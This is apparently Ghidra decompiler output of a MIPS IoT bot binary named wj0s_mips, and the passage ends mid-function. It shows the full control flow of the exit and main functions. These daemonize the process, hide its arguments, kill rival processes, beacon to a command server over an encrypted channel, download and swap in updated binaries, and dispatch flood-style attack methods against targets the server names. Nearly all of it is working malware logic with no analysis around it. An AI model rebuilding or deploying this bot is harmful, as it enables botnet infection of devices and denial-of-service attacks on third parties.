/*
 * Decompilato con Ghidra 11.4.3
 * Programma: wj0s_mips
 * Architettura: MIPS:BE:32:default
 * Filtro funzioni: .*
 */

// ---- _init @ 00018f40 ----

int _init(EVP_PKEY_CTX *ctx)

{
  int in_v0;
  
  return in_v0;
}

// ---- exit @ 00018f60 ----

void exit(int __status)

{
  bool bVar1;
  int iVar2;
  undefined4 uVar3;
  int iVar4;
  int iVar5;
  uint *puVar6;
  undefined2 uVar8;
  undefined1 *puVar7;
  uint uVar9;
  uint *puVar10;
  undefined1 *puVar11;
  int *in_a1;
  undefined4 *puVar12;
  undefined4 *puVar13;
  undefined4 *puVar14;
  int *piVar15;
  int iVar16;
  undefined *puVar17;
  code *pcVar18;
  int iVar19;
  undefined8 uVar20;
  uint uStack_1af8;
  undefined1 auStack_1af4 [128];
  undefined4 uStack_1a74;
  undefined4 uStack_af8;
  undefined4 uStack_af4;
  undefined4 uStack_af0;
  undefined4 uStack_aec;
  undefined4 uStack_ae8;
  undefined4 uStack_ae4;
  undefined4 uStack_ae0;
  undefined4 uStack_adc;
  int iStack_8dc;
  undefined1 auStack_8d8 [508];
  undefined4 uStack_6dc;
  undefined1 auStack_6d8 [508];
  undefined1 auStack_4dc [5];
  undefined1 auStack_4d7 [2];
  undefined1 auStack_4d5 [249];
  undefined1 auStack_3dc [256];
  undefined1 auStack_2dc [256];
  uint uStack_1dc;
  undefined1 auStack_1d8 [124];
  undefined4 auStack_15c [16];
  undefined1 auStack_11c [64];
  undefined4 uStack_dc;
  undefined4 uStack_d8;
  undefined4 uStack_d4;
  undefined4 uStack_d0;
  undefined4 uStack_cc;
  undefined4 uStack_c8;
  undefined4 uStack_c4;
  undefined4 uStack_c0;
  undefined2 uStack_bc;
  undefined2 uStack_ba;
  int iStack_b8;
  undefined4 uStack_b4;
  undefined4 uStack_b0;
  undefined4 uStack_a8;
  undefined4 uStack_a4;
  undefined4 uStack_a0;
  undefined4 uStack_9c;
  undefined1 auStack_98 [12];
  int *piStack_8c;
  undefined4 uStack_88;
  int iStack_84;
  undefined1 *puStack_80;
  undefined1 *puStack_7c;
  undefined1 *puStack_78;
  code *pcStack_74;
  int *piStack_70;
  undefined8 uStack_6c;
  int iStack_64;
  undefined4 *puStack_60;
  int iStack_5c;
  int iStack_58;
  undefined4 *puStack_54;
  undefined4 *puStack_50;
  undefined4 *puStack_4c;
  
  (*(code *)PTR_dummy_0008fe80)();
  (*(code *)PTR_libc_exit_fini_0008fe84)();
  (*(code *)PTR___stdio_exit_needed_0008fe88)();
  puVar17 = PTR__Exit_0008fe8c;
  (*(code *)PTR__Exit_0008fe8c)();
  (**(code **)(puVar17 + 0x76ecc))();
  if ((0 < __status) && (*in_a1 != 0)) {
    hide_argv();
  }
  hide_prctl();
  (**(code **)(puVar17 + 0x76ec4))(0xd,1);
  puStack_78 = auStack_1af4;
  (**(code **)(puVar17 + 0x76ed8))(puStack_78,0,0x88);
  uStack_1af8 = *(int *)(puVar17 + 0x76ee0) - 0x57b4;
  uStack_1a74 = 0x10000000;
  (**(code **)(puVar17 + 0x76edc))(0xb,&uStack_1af8,0);
  (**(code **)(puVar17 + 0x76edc))(6,&uStack_1af8,0);
  (**(code **)(puVar17 + 0x76edc))(10,&uStack_1af8,0);
  (**(code **)(puVar17 + 0x76edc))(8,&uStack_1af8,0);
  (**(code **)(puVar17 + 0x76edc))(4,&uStack_1af8,0);
  iVar2 = (**(code **)(puVar17 + 0x76ee4))();
  if ((((-1 < iVar2) && (iVar2 == 0)) && (iVar2 = (**(code **)(puVar17 + 0x76ee8))(), -1 < iVar2))
     && ((iVar2 = (**(code **)(puVar17 + 0x76ee4))(), -1 < iVar2 && (iVar2 == 0)))) {
    (**(code **)(puVar17 + 0x76eec))(0);
    iVar2 = (**(code **)(puVar17 + 0x76ef0))(*(int *)(puVar17 + 0x76ec0) + 0x1f98);
    if (-1 < iVar2) {
      iVar2 = (**(code **)(puVar17 + 0x76ef4))(*(int *)(puVar17 + 0x76ec0) + -0x2b80,2);
      if (-1 < iVar2) {
        puStack_80 = (undefined1 *)iVar2;
        (**(code **)(puVar17 + 0x76ef8))(iVar2,0);
        (**(code **)(puVar17 + 0x76ef8))(puStack_80,1);
        (**(code **)(puVar17 + 0x76ef8))(puStack_80,2);
        if (2 < (int)puStack_80) {
          (**(code **)(puVar17 + 0x76efc))();
        }
      }
      (**(code **)(puVar17 + 0x76ec4))(0x12,1);
      stealth_init();
      iVar2 = ensure_single_instance(0xbbe6);
      iVar16 = *(int *)(puVar17 + 0x76f54);
      *(int *)(iVar16 + -0x420) = iVar2;
      if (-1 < iVar2) {
        uVar3 = (**(code **)(puVar17 + 0x76f08))();
        whitelist_self_pid(uVar3);
        iVar2 = sys_duplicate_running();
        if (iVar2 == 0) {
          util_get_binary_arch(auStack_11c,0x40);
          iVar2 = (**(code **)(puVar17 + 0x76f18))(0x54);
          if (iVar2 < 1) {
            iVar2 = 1;
          }
          iVar4 = (**(code **)(puVar17 + 0x76f18))(0x55);
          iVar5 = (**(code **)(puVar17 + 0x76f18))(0x1e);
          uVar9 = 0;
          if (0 < iVar4) {
            if (0 < iVar5) {
              uVar9 = (int)((ulonglong)((longlong)iVar4 * (longlong)iVar5) >> 0x20) << 0xc |
                      (uint)((longlong)iVar4 * (longlong)iVar5) >> 0x14;
            }
          }
          puStack_7c = auStack_2dc;
          (**(code **)(puVar17 + 0x76f1c))
                    (puStack_7c,0x100,*(int *)(puVar17 + 0x76ec0) + -0x2b74,auStack_11c,iVar2,uVar9,
                     100);
          backoff_init(auStack_98,0);
          iVar2 = *(int *)(puVar17 + 0x76ec0);
          pcStack_74 = (code *)(*(int *)(puVar17 + 0x76ee0) + -0x5870);
          iStack_58 = *(int *)(puVar17 + 0x76ec0);
          iStack_64 = iVar2 + -0x2a68;
LAB_00019430:
          while( true ) {
            puStack_80 = auStack_3dc;
            (*pcStack_74)();
            iVar4 = resolv_lookup_fast();
            (**(code **)(puVar17 + 0x76ed8))(puStack_80,0,0x100);
            if (iVar4 != 0) break;
LAB_00019480:
            backoff_wait(auStack_98,0);
          }
          puVar6 = (uint *)(**(code **)(puVar17 + 0x76f2c))(2,2,0);
          if ((int)puVar6 < 0) goto LAB_00019480;
          iStack_b8 = 0;
          uStack_b4 = 0;
          uStack_b0 = 0;
          uStack_ba = 0;
          uStack_bc = 2;
          uVar8 = (**(code **)(puVar17 + 0x76f30))(0x1a6f);
          _uStack_bc = CONCAT22(uStack_bc,uVar8);
          iStack_b8 = iVar4;
          iVar4 = (**(code **)(puVar17 + 0x76f34))(puVar6,&uStack_bc,0x10);
          if (iVar4 < 0) {
            (**(code **)(puVar17 + 0x76efc))(puVar6);
            goto LAB_00019480;
          }
          backoff_reset(auStack_98);
          uVar3 = (**(code **)(puVar17 + 0x76f3c))(puStack_7c);
          iVar4 = crypto_send_packet(puVar6,puStack_7c,uVar3);
          if (-1 < iVar4) {
            iStack_84 = 0;
            piStack_70 = &iStack_84;
            iVar4 = crypto_recv_packet(puVar6,auStack_4dc,0xff,&iStack_84);
            if (-1 < iVar4) {
              pcVar18 = *(code **)(puVar17 + 0x76f4c);
              auStack_4dc[iStack_84] = 0;
              iVar4 = (*pcVar18)(auStack_4dc,iStack_58 + -0x2b60);
              if (iVar4 != 0) goto LAB_00019624;
              (**(code **)(puVar17 + 0x76efc))(puVar6);
LAB_00019614:
              while( true ) {
                (**(code **)(puVar17 + 0x76f50))(0);
LAB_00019624:
                iVar4 = (**(code **)(puVar17 + 0x76f4c))
                                  (auStack_4dc,*(int *)(puVar17 + 0x76ec0) + -0x2b54);
                if (iVar4 != 0) goto LAB_00019570;
                if (*(int *)(*(int *)(puVar17 + 0x76f54) + 0xa50) != 0) break;
                pcVar18 = *(code **)(puVar17 + 0x76ee4);
                *(undefined4 *)(*(int *)(puVar17 + 0x76f54) + 0xa50) = 1;
                iVar4 = (*pcVar18)();
                if ((0 < iVar4) || (iVar4 == -1)) break;
                if (-1 < *(int *)(iVar16 + -0x420)) {
                  (**(code **)(puVar17 + 0x76efc))();
                  *(undefined4 *)(iVar16 + -0x420) = 0xffffffff;
                }
                rival_killer_init();
                killer_init();
                locker_init();
                (**(code **)(puVar17 + 0x76f64))();
                decoys_burn();
              }
              uVar9 = rand_next();
              puStack_80 = (undefined1 *)((uVar9 & 0xf) + 10);
              iStack_5c = *(int *)(puVar17 + 0x76ec0) + -0x2b50;
              uStack_6c = 0;
LAB_0001975c:
              do {
                uVar20 = (**(code **)(puVar17 + 0x76f70))(0);
                puVar7 = (undefined1 *)uVar20 + -uStack_6c._4_4_;
                iVar4 = ((int)((ulonglong)uVar20 >> 0x20) - uStack_6c._0_4_) -
                        (uint)((undefined1 *)uVar20 < puVar7);
                if ((-1 < iVar4) && (((int)puStack_80 >> 0x1f != iVar4 || (puStack_80 <= puVar7))))
                {
                  uStack_1af8 = 0x50494e47;
                  auStack_1af4[0] = 0;
                  iVar4 = crypto_send_packet(puVar6,&uStack_1af8,4);
                  if (iVar4 < 0) goto LAB_00019570;
                  uVar9 = rand_next();
                  puStack_80 = (undefined1 *)((uVar9 & 0xf) + 10);
                  uStack_6c = uVar20;
                }
                uStack_a8 = 0;
                uStack_a4 = 1;
                uStack_a0 = 0;
                uStack_9c = 0;
                (**(code **)(puVar17 + 0x76f74))(puVar6,0xffff,0x42,&uStack_a8,0x10);
                iVar5 = crypto_recv_packet(puVar6,auStack_4dc,0xff,piStack_70);
                iVar4 = iStack_5c;
              } while ((iVar5 != 0) || (iStack_84 == 0));
              pcVar18 = *(code **)(puVar17 + 0x76f78);
              auStack_4dc[iStack_84] = 0;
              iVar4 = (*pcVar18)(auStack_4dc,iVar4,7);
              puVar10 = &uStack_1af8;
              if (iVar4 != 0) {
                iVar4 = (**(code **)(puVar17 + 0x76f78))
                                  (auStack_4dc,*(int *)(puVar17 + 0x76ec0) + -0x2aa0,5);
                if (iVar4 == 0) {
                  iVar4 = (**(code **)(puVar17 + 0x76fbc))(auStack_4d7);
                  iVar5 = *(int *)(puVar17 + 0x76f54);
                  piVar15 = (int *)(iVar5 + 0xa54);
                  do {
                    if ((0 < piVar15[1]) && ((iVar4 == 0 || (*piVar15 == iVar4)))) {
                      (**(code **)(puVar17 + 0x76f80))(piVar15[1],9);
                      *piVar15 = 0;
                      piVar15[1] = 0;
                    }
                    piVar15 = piVar15 + 2;
                  } while (piVar15 != (int *)(iVar5 + 0xc54));
                }
                else {
                  iVar4 = (**(code **)(puVar17 + 0x76f4c))
                                    (auStack_4dc,*(int *)(puVar17 + 0x76ec0) + -0x2a98);
                  if (iVar4 == 0) {
                    iVar4 = *(int *)(puVar17 + 0x76f54);
                    puVar12 = (undefined4 *)(iVar4 + 0xa54);
                    do {
                      if (0 < (int)puVar12[1]) {
                        (**(code **)(puVar17 + 0x76f80))(puVar12[1],9);
                        *puVar12 = 0;
                        puVar12[1] = 0;
                      }
                      puVar12 = puVar12 + 2;
                    } while ((undefined4 *)(iVar4 + 0xc54) != puVar12);
                    uStack_1dc = 0;
                    (**(code **)(puVar17 + 0x76ed8))(auStack_1d8,0,0x7c);
                    (*pcStack_74)(&uStack_1dc);
                    puStack_60 = &uStack_dc;
                    uStack_dc = 0;
                    uStack_d8 = 0;
                    uStack_d4 = 0;
                    uStack_d0 = 0;
                    uStack_cc = 0;
                    uStack_c8 = 0;
                    uStack_c4 = 0;
                    uStack_c0 = 0;
                    util_get_binary_arch(puStack_60,0x20);
                    uStack_6dc = 0;
                    (**(code **)(puVar17 + 0x76ed8))(auStack_6d8,0,0x1fc);
                    puStack_54 = *(undefined4 **)(puVar17 + 0x76ec0);
                    iVar4 = (**(code **)(puVar17 + 0x76fc0))(puStack_54 + -0xaa4,&uStack_6dc,0x1ff);
                    puVar12 = puStack_60;
                    if (0 < iVar4) {
                      auStack_6d8[iVar4 + -4] = 0;
                    }
                    puStack_60 = (undefined4 *)util_get_binary_name_by_arch(puVar12);
                    iVar4 = (**(code **)(puVar17 + 0x76fc8))
                                      (&uStack_6dc,*(int *)(puVar17 + 0x76ec0) + -0x2a80);
                    puVar12 = puStack_60;
                    if (iVar4 != 0) {
                      puVar12 = auStack_15c;
                      (**(code **)(puVar17 + 0x76f1c))
                                (puVar12,0x40,*(int *)(puVar17 + 0x76ec0) + -0x2a74,puStack_60);
                    }
                    puStack_60 = puVar12;
                    iVar4 = util_download_bin_with_tools(puVar12,iVar2 + -0x2a68);
                    if (iVar4 < 1) {
                      iVar4 = util_ftp_download_file(&uStack_1dc,0xe34,puStack_60,iVar2 + -0x2a68);
                      if (iVar4 < 1) goto LAB_0001975c;
                    }
                    iVar4 = util_verify_elf_magic(iStack_64);
                    if (iVar4 != 0) {
                      (**(code **)(puVar17 + 0x76efc))(puVar6);
                      killer_kill();
                      locker_kill();
                      iStack_8dc = 0;
                      (**(code **)(puVar17 + 0x76ed8))(auStack_8d8,0,0x1fc);
                      iVar4 = (**(code **)(puVar17 + 0x76fc0))
                                        (*(int *)(puVar17 + 0x76ec0) + -0x2a90,&iStack_8dc,0x1ff);
                      if (iVar4 < 1) goto LAB_00019570;
                      pcVar18 = *(code **)(puVar17 + 0x76ef4);
                      auStack_8d8[iVar4 + -4] = 0;
                      puVar7 = (undefined1 *)(*pcVar18)(&iStack_8dc,0);
                      if (puVar7 != (undefined1 *)0xffffffff) {
                        uStack_1af8 = 0;
                        puStack_80 = puVar7;
                        iVar4 = (**(code **)(puVar17 + 0x76fdc))(puVar7,0x40046601,puVar10);
                        if (iVar4 == 0) {
                          uStack_1af8 = uStack_1af8 & 0xffffffcf;
                          (**(code **)(puVar17 + 0x76fdc))(puStack_80,0x80046602,puVar10);
                        }
                        (**(code **)(puVar17 + 0x76efc))(puStack_80);
                      }
                      (**(code **)(puVar17 + 0x76f1c))
                                (&uStack_af8,0x21c,*(int *)(puVar17 + 0x76ec0) + -0x2a54,&iStack_8dc
                                );
                      (**(code **)(puVar17 + 0x76fe0))(&iStack_8dc,&uStack_af8);
                      puStack_80 = (undefined1 *)(**(code **)(puVar17 + 0x76ef4))(iVar2 + -0x2a68,0)
                      ;
                      puVar7 = (undefined1 *)
                               (**(code **)(puVar17 + 0x76ef4))(&iStack_8dc,0x301,0x1ed);
                      if ((int)puStack_80 < 0) {
                        puVar11 = puVar7;
                        if (-1 < (int)puVar7) goto LAB_0001a284;
                      }
                      else {
                        puVar11 = puStack_80;
                        if (-1 < (int)puVar7) goto LAB_0001a15c;
LAB_0001a284:
                        (**(code **)(puVar17 + 0x76efc))(puVar11);
                      }
                      (**(code **)(puVar17 + 0x76fe0))(&uStack_af8,&iStack_8dc);
                      (**(code **)(puVar17 + 0x76fe8))(iVar2 + -0x2a68);
                      goto LAB_00019570;
                    }
                    (**(code **)(puVar17 + 0x76fe8))(iStack_64);
                  }
                }
                goto LAB_0001975c;
              }
              uStack_af8 = 0;
              uStack_af4 = 0;
              uStack_af0 = 0;
              uStack_aec = 0;
              uStack_ae8 = 0;
              uStack_ae4 = 0;
              uStack_ae0 = 0;
              uStack_adc = 0;
              uStack_1af8 = 0;
              (**(code **)(puVar17 + 0x76ed8))(puStack_78,0,0xfc);
              uStack_1dc = 0;
              uStack_6dc = 0;
              iStack_8dc = 0;
              iVar4 = (**(code **)(puVar17 + 0x76f7c))
                                (auStack_4d5,*(int *)(puVar17 + 0x76ec0) + -0x2b48,&uStack_af8,
                                 &uStack_1af8,&uStack_1dc,&uStack_6dc,&iStack_8dc);
              if (iVar4 < 4) goto LAB_0001975c;
              puVar12 = (undefined4 *)(*(int *)(puVar17 + 0x76f54) + 0xa54);
              puVar14 = (undefined4 *)(*(int *)(puVar17 + 0x76f54) + 0xc54);
              bVar1 = false;
              puVar13 = puVar12;
              puStack_60 = puVar12;
              do {
                if (0 < (int)puVar13[1]) {
                  puStack_54 = puVar13;
                  puStack_50 = puVar12;
                  puStack_4c = puVar14;
                  iVar4 = (**(code **)(puVar17 + 0x76f80))(puVar13[1],0);
                  puVar12 = puStack_50;
                  puVar13 = puStack_54;
                  puVar14 = puStack_4c;
                  if (iVar4 == 0) {
                    bVar1 = true;
                  }
                  else {
                    puStack_54[1] = 0;
                    *puStack_54 = 0;
                  }
                }
                puVar13 = puVar13 + 2;
              } while (puVar13 != puVar14);
              if (bVar1) goto LAB_0001975c;
              puStack_54 = puVar12;
              iVar4 = (**(code **)(puVar17 + 0x76ee4))();
              if (iVar4 != 0) {
                if ((0 < iVar4) && (puVar12 = puStack_54, iVar5 = 0, 0 < iStack_8dc)) {
                  do {
                    iVar19 = iVar5 + 1;
                    if (puVar12[1] == 0) {
                      puStack_60[iVar5 * 2] = iStack_8dc;
                      (puStack_60 + iVar5 * 2)[1] = iVar4;
                      break;
                    }
                    puVar12 = puVar12 + 2;
                    iVar5 = iVar19;
                  } while (iVar19 != 0x40);
                }
                goto LAB_0001975c;
              }
              if (-1 < *(int *)(iVar16 + -0x420)) {
                (**(code **)(puVar17 + 0x76efc))();
                *(undefined4 *)(iVar16 + -0x420) = 0xffffffff;
              }
              puVar6 = (uint *)resolve_target(puVar10);
              iVar4 = (**(code **)(puVar17 + 0x76f4c))
                                (&uStack_af8,*(int *)(puVar17 + 0x76ec0) + -0x2b2c);
              if (iVar4 == 0) {
                uVar9 = uStack_1dc & 0xffff;
                pcVar18 = *(code **)(puVar17 + 0x76f88);
                puVar10 = puVar6;
              }
              else {
                iVar4 = (**(code **)(puVar17 + 0x76f4c))
                                  (&uStack_af8,*(int *)(puVar17 + 0x76ec0) + -0x2b20);
                if (iVar4 == 0) {
                  uVar9 = uStack_1dc & 0xffff;
                  pcVar18 = *(code **)(puVar17 + 0x76f8c);
                  puVar10 = puVar6;
                }
                else {
                  iVar4 = (**(code **)(puVar17 + 0x76f4c))
                                    (&uStack_af8,*(int *)(puVar17 + 0x76ec0) + -0x2b14);
                  if (iVar4 == 0) {
                    uVar9 = uStack_1dc & 0xffff;
                    pcVar18 = *(code **)(puVar17 + 0x76f90);
                    puVar10 = puVar6;
                  }
                  else {
                    iVar4 = (**(code **)(puVar17 + 0x76f4c))
                                      (&uStack_af8,*(int *)(puVar17 + 0x76ec0) + -0x2b08);
                    if (iVar4 == 0) {
                      uVar9 = uStack_1dc & 0xffff;
                      pcVar18 = *(code **)(puVar17 + 0x76f94);
                      puVar10 = puVar6;
                    }
                    else {
                      iVar4 = (**(code **)(puVar17 + 0x76f4c))
                                        (&uStack_af8,*(int *)(puVar17 + 0x76ec0) + -0x2b04);
                      if (iVar4 == 0) {
                        uVar9 = uStack_1dc & 0xffff;
                        pcVar18 = *(code **)(puVar17 + 0x76f98);
                        puVar10 = puVar6;
                      }
                      else {
                        iVar4 = (**(code **)(puVar17 + 0x76f4c))
                                          (&uStack_af8,*(int *)(puVar17 + 0x76ec0) + -0x2afc);
                        if (iVar4 == 0) {
                          uVar9 = uStack_1dc & 0xffff;
                          pcVar18 = *(code **)(puVar17 + 0x76f9c);
                          puVar10 = puVar6;
                        }
                        else {
                          iVar4 = (**(code **)(puVar17 + 0x76f4c))
                                            (&uStack_af8,*(int *)(puVar17 + 0x76ec0) + -0x2af4);
                          if (iVar4 == 0) {
                            uVar9 = uStack_1dc & 0xffff;
                            pcVar18 = *(code **)(puVar17 + 0x76fa0);
                            puVar10 = puVar6;
                          }
                          else {
                            iVar4 = (**(code **)(puVar17 + 0x76f4c))
                                              (&uStack_af8,*(int *)(puVar17 + 0x76ec0) + -0x2ae8);
                            if (iVar4 == 0) {
                              uVar9 = uStack_1dc & 0xffff;
                              pcVar18 = *(code **)(puVar17 + 0x76fa4);
                              puVar10 = puVar6;
                            }
                            else {
                              iVar4 = (**(code **)(puVar17 + 0x76f4c))
                                                (&uStack_af8,*(int *)(puVar17 + 0x76ec0) + -0x2adc);
                              if (iVar4 == 0) {
                                uVar9 = uStack_1dc & 0xffff;
                                pcVar18 = *(code **)(puVar17 + 0x76fa8);
                                puVar10 = puVar6;
                              }
                              else {
                                iVar4 = (**(code **)(puVar17 + 0x76f4c))
                                                  (&uStack_af8,*(int *)(puVar17 + 0x76ec0) + -0x2ad0
                                                  );
                                if (iVar4 == 0) {
                                  uVar9 = uStack_1dc & 0xffff;
                                  pcVar18 = *(code **)(puVar17 + 0x76fac);
                                }
                                else {
                                  iVar4 = (**(code **)(puVar17 + 0x76f4c))
                                                    (&uStack_af8,
                                                     *(int *)(puVar17 + 0x76ec0) + -0x2ac4);
                                  if (iVar4 == 0) {
                                    uVar9 = uStack_1dc & 0xffff;
                                    pcVar18 = *(code **)(puVar17 + 0x76fb0);
                                  }
                                  else {
                                    iVar4 = (**(code **)(puVar17 + 0x76f4c))
                                                      (&uStack_af8,
                                                       *(int *)(puVar17 + 0x76ec0) + -0x2ab8);
                                    if (iVar4 != 0) {
                                      iVar4 = (**(code **)(puVar17 + 0x76f4c))
                                                        (&uStack_af8,
                                                         *(int *)(puVar17 + 0x76ec0) + -0x2aac);
                                      if (iVar4 != 0) {
                                        iVar4 = (**(code **)(puVar17 + 0x76f4c))
                                                          (&uStack_af8,
                                                           *(int *)(puVar17 + 0x76ec0) + -0x2aa8);
                                        if (iVar4 != 0) goto LAB_00019614;
                                      }
                                      util_run_external_method
                                                (&uStack_af8,puVar10,uStack_1dc & 0xffff,uStack_6dc)
                                      ;
                                      goto LAB_00019614;
                                    }
                                    uVar9 = uStack_1dc & 0xffff;
                                    pcVar18 = *(code **)(puVar17 + 0x76fb4);
                                  }
                                }
                              }
                            }
                          }
                        }
                      }
                    }
                  }
                }
              }
              (*pcVar18)(puVar10,uVar9,uStack_6dc);
              goto LAB_00019614;
            }
          }
          goto LAB_00019570;
        }
      }
    }
  }
  return;
LAB_0001a15c:
  while( true ) {
    iVar4 = (**(code **)(puVar17 + 0x76fe4))(puStack_80,puVar10,0x1000);
    if (iVar4 < 1) break;
    (**(code **)(puVar17 + 0x76ff4))(puVar7,puVar10,iVar4);
  }
  (**(code **)(puVar17 + 0x76efc))(puStack_80);
  (**(code **)(puVar17 + 0x76efc))(puVar7);
  (**(code **)(puVar17 + 0x76fe8))(iVar2 + -0x2a68);
  (**(code **)(puVar17 + 0x76fe8))(&uStack_af8);
  uStack_88 = 0;
  piStack_8c = &iStack_8dc;
  if (-1 < *(int *)(*(int *)(puVar17 + 0x76f54) + -0x420)) {
    (**(code **)(puVar17 + 0x76efc))();
  }
  (**(code **)(puVar17 + 0x76fec))(&iStack_8dc,&piStack_8c);
LAB_00019570:
  (**(code **)(puVar17 + 0x76efc))(puVar6);
  (**(code **)(puVar17 + 0x76f44))(5);
  goto LAB_00019430;
}

// ---- main @ 00018fd0 ----

undefined4 main(int param_1,int *param_2)

{
  bool bVar1;
  undefined *puVar2;
  undefined *puVar3;
  undefined *puVar4;
  int iVar5;
  undefined4 uVar6;
  int iVar7;
  int iVar8;
  undefined **ppuVar9;
  undefined2 uVar11;
  undefined1 *puVar10;
  uint uVar12;
  undefined **ppuVar13;
  undefined1 *puVar14;
  undefined4 *puVar15;
  undefined4 *puVar16;
  int *piVar17;
  code *pcVar18;
  int *piVar19;
  undefined4 *puVar20;
  undefined8 uVar21;
  undefined *local_1ad8;
  undefined1 local_1ad4 [128];
  undefined4 local_1a54;
  undefined4 local_ad8;
  undefined4 local_ad4;
  undefined4 local_ad0;
  undefined4 local_acc;
  undefined4 local_ac8;
  undefined4 local_ac4;
  undefined4 local_ac0;
  undefined4 local_abc;
  int local_8bc;
  undefined1 auStack_8b8 [508];
  undefined4 local_6bc;
  undefined1 auStack_6b8 [508];
  undefined1 auStack_4bc [5];
  undefined1 auStack_4b7 [2];
  undefined1 auStack_4b5 [249];
  undefined1 auStack_3bc [256];
  undefined1 auStack_2bc [256];
  uint local_1bc;
  undefined1 auStack_1b8 [124];
  undefined4 auStack_13c [16];
  undefined1 auStack_fc [64];
  undefined4 local_bc;
  undefined4 local_b8;
  undefined4 local_b4;
  undefined4 local_b0;
  undefined4 local_ac;
  undefined4 local_a8;
  undefined4 local_a4;
  undefined4 local_a0;
  undefined2 local_9c;
  undefined2 uStack_9a;
  int local_98;
  undefined4 local_94;
  undefined4 local_90;
  undefined4 local_88;
  undefined4 local_84;
  undefined4 local_80;
  undefined4 local_7c;
  undefined1 auStack_78 [12];
  int *local_6c;
  undefined4 local_68;
  int local_64;
  undefined1 *local_60;
  undefined1 *local_5c;
  undefined1 *local_58;
  code *local_54;
  int *local_50;
  undefined8 local_4c;
  undefined *local_44;
  undefined4 *local_40;
  undefined *local_3c;
  undefined *local_38;
  undefined4 *local_34;
  undefined4 *local_30;
  undefined4 *local_2c;
  
  (*(code *)PTR_strings_init_0008fe9c)();
  if ((0 < param_1) && (*param_2 != 0)) {
    hide_argv();
  }
  hide_prctl();
  (*(code *)PTR_signal_0008fe94)(0xd,1);
  local_58 = local_1ad4;
  (*(code *)PTR_memset_0008fea8)(local_58,0,0x88);
  local_1ad8 = PTR_LAB_0008feb0 + -0x57b4;
  local_1a54 = 0x10000000;
  (*(code *)PTR_sigaction_0008feac)(0xb,&local_1ad8,0);
  (*(code *)PTR_sigaction_0008feac)(6,&local_1ad8,0);
  (*(code *)PTR_sigaction_0008feac)(10,&local_1ad8,0);
  (*(code *)PTR_sigaction_0008feac)(8,&local_1ad8,0);
  (*(code *)PTR_sigaction_0008feac)(4,&local_1ad8,0);
  iVar5 = (*(code *)PTR_fork_0008feb4)();
  if (iVar5 < 0) {
LAB_0001a2ec:
    uVar6 = 1;
  }
  else {
    if (iVar5 == 0) {
      iVar5 = (*(code *)PTR_setsid_0008feb8)();
      if (iVar5 < 0) {
        return 1;
      }
      iVar5 = (*(code *)PTR_fork_0008feb4)();
      if (iVar5 < 0) goto LAB_0001a2ec;
      if (iVar5 != 0) {
        return 0;
      }
      (*(code *)PTR_umask_0008febc)(0);
      iVar5 = (*(code *)PTR_chdir_0008fec0)(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x1f98);
      if (iVar5 < 0) {
        return 1;
      }
      iVar5 = (*(code *)PTR_open_0008fec4)
                        (PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b80,2);
      if (-1 < iVar5) {
        local_60 = (undefined1 *)iVar5;
        (*(code *)PTR_dup2_0008fec8)(iVar5,0);
        (*(code *)PTR_dup2_0008fec8)(local_60,1);
        (*(code *)PTR_dup2_0008fec8)(local_60,2);
        if (2 < (int)local_60) {
          (*(code *)PTR_close_0008fecc)();
        }
      }
      (*(code *)PTR_signal_0008fe94)(0x12,1);
      stealth_init();
      iVar5 = ensure_single_instance(0xbbe6);
      puVar4 = PTR_PTR_0008ff24;
      *(int *)(PTR_PTR_0008ff24 + -0x420) = iVar5;
      if (-1 < iVar5) {
        uVar6 = (*(code *)PTR_getpid_0008fed8)();
        whitelist_self_pid(uVar6);
        iVar5 = sys_duplicate_running();
        if (iVar5 != 0) {
          return 0;
        }
        util_get_binary_arch(auStack_fc,0x40);
        iVar5 = (*(code *)PTR_sysconf_0008fee8)(0x54);
        if (iVar5 < 1) {
          iVar5 = 1;
        }
        iVar7 = (*(code *)PTR_sysconf_0008fee8)(0x55);
        iVar8 = (*(code *)PTR_sysconf_0008fee8)(0x1e);
        uVar12 = 0;
        if (0 < iVar7) {
          if (0 < iVar8) {
            uVar12 = (int)((ulonglong)((longlong)iVar7 * (longlong)iVar8) >> 0x20) << 0xc |
                     (uint)((longlong)iVar7 * (longlong)iVar8) >> 0x14;
          }
        }
        local_5c = auStack_2bc;
        (*(code *)PTR_snprintf_0008feec)
                  (local_5c,0x100,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b74,auStack_fc
                   ,iVar5,uVar12,100);
        backoff_init(auStack_78,0);
        puVar2 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
        local_54 = (code *)(PTR_LAB_0008feb0 + -0x5870);
        local_38 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
        local_44 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2a68;
LAB_00019430:
        while( true ) {
          local_60 = auStack_3bc;
          (*local_54)();
          iVar5 = resolv_lookup_fast();
          (*(code *)PTR_memset_0008fea8)(local_60,0,0x100);
          if (iVar5 != 0) break;
LAB_00019480:
          backoff_wait(auStack_78,0);
        }
        ppuVar9 = (undefined **)(*(code *)PTR_socket_0008fefc)(2,2,0);
        if ((int)ppuVar9 < 0) goto LAB_00019480;
        local_98 = 0;
        local_94 = 0;
        local_90 = 0;
        uStack_9a = 0;
        local_9c = 2;
        uVar11 = (*(code *)PTR_htons_0008ff00)(0x1a6f);
        _local_9c = CONCAT22(local_9c,uVar11);
        local_98 = iVar5;
        iVar5 = (*(code *)PTR_connect_0008ff04)(ppuVar9,&local_9c,0x10);
        if (iVar5 < 0) {
          (*(code *)PTR_close_0008fecc)(ppuVar9);
          goto LAB_00019480;
        }
        backoff_reset(auStack_78);
        uVar6 = (*(code *)PTR_strlen_0008ff0c)(local_5c);
        iVar5 = crypto_send_packet(ppuVar9,local_5c,uVar6);
        if (-1 < iVar5) {
          local_64 = 0;
          local_50 = &local_64;
          iVar5 = crypto_recv_packet(ppuVar9,auStack_4bc,0xff,&local_64);
          if (-1 < iVar5) {
            auStack_4bc[local_64] = 0;
            iVar5 = (*(code *)PTR_strcmp_0008ff1c)(auStack_4bc,local_38 + -0x2b60);
            if (iVar5 != 0) goto LAB_00019624;
            (*(code *)PTR_close_0008fecc)(ppuVar9);
LAB_00019614:
            do {
              (*(code *)PTR__exit_0008ff20)(0);
LAB_00019624:
              iVar5 = (*(code *)PTR_strcmp_0008ff1c)
                                (auStack_4bc,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2b54
                                );
              puVar3 = PTR_fork_0008feb4;
              if (iVar5 != 0) break;
